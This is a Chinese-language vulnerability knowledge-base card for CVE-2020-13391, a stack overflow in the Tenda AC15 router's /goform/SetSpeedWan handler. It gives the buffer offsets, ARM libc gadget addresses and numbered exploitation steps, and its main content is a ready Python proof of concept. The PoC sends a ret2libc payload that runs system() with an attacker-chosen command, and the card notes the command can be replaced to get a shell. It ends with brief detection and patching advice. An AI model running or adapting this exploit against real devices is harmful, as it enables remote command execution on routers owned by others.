---
id: binary-pwn-stack-tenda-ac15-setspeedwan-speed-dir-sprintf-arm-rop
title: Tenda AC15 httpd SetSpeedWan speed_dir sprintf 栈溢出：用户区偏移 25、返回地址偏移 35，末尾分号截断 JSON 后缀 ROP 调 system（CVE-2020-13391）
type: scenario
domain: binary
path: binary/pwn/stack
technique: tenda-ac15-setspeedwan-speed-dir-sprintf-arm-rop
tags:
- pwn
- stack-overflow
- arm
- router
- firmware
- tenda
- httpd
- rop
- ret2libc
- iot
cve:
- CVE-2020-13391
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-18'
affected_versions: Tenda AC6 V1.0 V15.03.05.19_multi_TD01、AC9 V1.0 V15.03.05.19(6318)_CN、AC9 V3.0 V15.03.06.42_multi、AC15 V1.0 V15.03.05.19_multi_TD01、AC18 V15.03.05.19(6318)_CN（原文 CVE 描述；复现固件 US_AC15V1.0BR_V15.03.05.19_multi_TD01）
verification:
  verified_by: verifier-V937
  verified_at: '2026-11-18T00:05:19+08:00'
  notes: 已对照原文及图03核对：CVE-2020-13391 与 /goform/SetSpeedWan speed_dir sprintf 描述一致；formSetSpeedWan 的 s[32]/[bp-3Ch]、JSON 前缀致用户区偏移25、填充35、后缀'}'用';'截断均与原文一致；图03断点 r0='echo hello;'/r3=system 证实。affected_versions 按原文 CVE 描述设备列表设置。dedup 与同批/既有 Tenda 卡为不同 CVE/接口/偏移；dup-scan 无涉及
url: /docs/binary/pwn/stack/binary-pwn-stack-tenda-ac15-setspeedwan-speed-dir-sprintf-arm-rop/
draft: false
kb_aliases:
- CVE-2020-13391
- formSetSpeedWan 栈溢出
- speed_dir 溢出
- Tenda AC15 /goform/SetSpeedWan
- speed_dir sprintf
---

## 一句话结论

Tenda AC15（V15.03.05.19）httpd 的 `POST /goform/SetSpeedWan` 把 `speed_dir` 参数用 `sprintf(s, "{\"errCode\":%d,\"speed_dir\":%s}", ...)` 拼进 `[bp-3Ch]` 的栈缓冲区 `s[32]`；用户可控内容从缓冲区偏移 25 开始，因此填充 35 字节即覆盖返回地址，接 ret2libc gadget 链执行 `system(cmd)`（CVE-2020-13391）。payload 末尾用 `;` 截断 sprintf 追加的 `}` 等后缀。

## 原理

- **入口**：`formSetSpeedWan` 用 `sub_2BA8C(a1, "speed_dir", "0")` 取参数，同时取 `ucloud_enable`、`password`；随后 `sprintf(s, "{\"errCode\":%d,\"speed_dir\":%s}", v15, speed_dir)` 生成 JSON 响应写回栈变量。
- **偏移计算**：`char s[32]; // [sp+30h] [bp-3Ch]`，用户可控的 `%s` 位于固定前缀 `{"errCode":<数字>,"speed_dir":` 之后，前缀长度使可控内容从 s 内偏移 25 开始；到返回地址 `bp` 的 0x3C 距离中减去 25，需要填充 `0x3C-25 = 35` 字节。原文实测 payload 为 `'a'*35 + 链`。
- **后缀问题**：sprintf 在 `%s` 后还会追加 `}`（JSON 收尾）；cmd 末尾加 `;` 后，`system("echo hello;}")` 中 `}` 作为后续命令报错但不影响前一条执行。gdb 断点显示 `r0 → 'echo hello;'`。
- **Gadget**：ARM32 uClibc httpd 无 PIE/Canary、NX；qemu-user libc 基址 `0xf659c000`（qemu-system `0x76dab000`），`system=+0x5A270`，`pop {r3,pc}=+0x18298`，`mov r0,sp; blx r3=+0x40cb8`。栈上命令串紧跟在 mov gadget 之后，`mov r0,sp` 正好指向它。
- **为什么成立**：NX 不妨碍复用 libc 的 system；无 PIE/Canary 且基址固定，偏移可复用；qemu 无 ASLR。

## 触发条件

- 目标为受影响 Tenda 固件（原文复现 US_AC15V1.0BR_V15.03.05.19_multi_TD01），Web 管理面可达。
- `/goform/SetSpeedWan` 可访问，PoC 携带 `Cookie: password=12345`（管理密码 cookie）。
- `speed_dir` 长度足够（>35 + 链长），且末尾带 `;`。
- 已知对应固件 libc 的 system/gadget 偏移与基址。

## 利用步骤

1. 解包固件，qemu-arm-static chroot 启动 httpd（调试时 `-g 9999` + gdb-multiarch）。
2. IDA 定位 `formSetSpeedWan`，确认 `speed_dir` 来源与 `sprintf` 格式串、`s[32]` 的栈偏移。
3. cyclic 定位返回地址偏移（原文换算为 35，即 0x3C 减前缀 25）；确认追加的 `}` 后缀。
4. 构造 `'a'*35 + p32(pop_r3) + p32(system) + p32(mov_r0) + cmd + ';'`，POST 到 `/goform/SetSpeedWan`。
5. 在 `blx r3` 处断点验证 r0 指向命令、r3=system；替换 cmd 拿 shell。

## PoC

```python
import requests
from pwn import *

cmd = "echo hello"
libc_base = 0xf659c000          # qemu-user；qemu-system 用 0x76dab000
system = libc_base + 0x5A270
mov_r0_ret_r3 = libc_base + 0x40cb8
pop_r3 = libc_base + 0x18298

payload = 'a' * 35
payload += p32(pop_r3) + p32(system) + p32(mov_r0_ret_r3) + cmd + ';'

url = "http://192.168.198.140/goform/SetSpeedWan"
cookie = {"Cookie": "password=12345"}
data = {"speed_dir": payload}
requests.post(url, cookies=cookie, data=data)
```

原文 qemu 调试断点处 `r0 → 'echo hello;'`、`r3 = system`，证明 `system(cmd)` 被调用。

## 变体与关联

- 同批同固件 CVE：`[[binary-pwn-stack-tenda-ac15-setnetcontrollist-list-strcpy-arm-rop]]`（CVE-2020-13394）、`[[binary-pwn-stack-tenda-ac15-setcfm-funcpara1-sprintf-arm-rop]]`（CVE-2020-13392）、`[[binary-pwn-stack-tenda-ac15-addressnat-entrys-mitinterface-sprintf-arm-rop]]`（CVE-2020-13390）。
- 同设备其他接口栈溢出：SetFirewallCfg（CVE-2023-27021）、SetMacFilterCfg、r7webssecurityhandler。
- 偏移换算要点：凡是 `sprintf` 带固定前缀的溢出，填充长度 = 到返回地址距离 − 固定前缀长度；带后缀时用 `;`/`#` 截断。
- 边界：CVE-2020-13393/13389 实为堆溢出，不能套用本模板。

## 检测与防御

- 厂商：`speed_dir` 做长度上限/字符白名单，改用 `snprintf`；开启 PIE/Canary；配置接口加鉴权。
- 部署：管理面仅内网、强口令、升级修复固件。
- 检测：`/goform/SetSpeedWan` 超长 `speed_dir`、含 `;` 与二进制 gadget 字节；设备异常外连/命令执行。
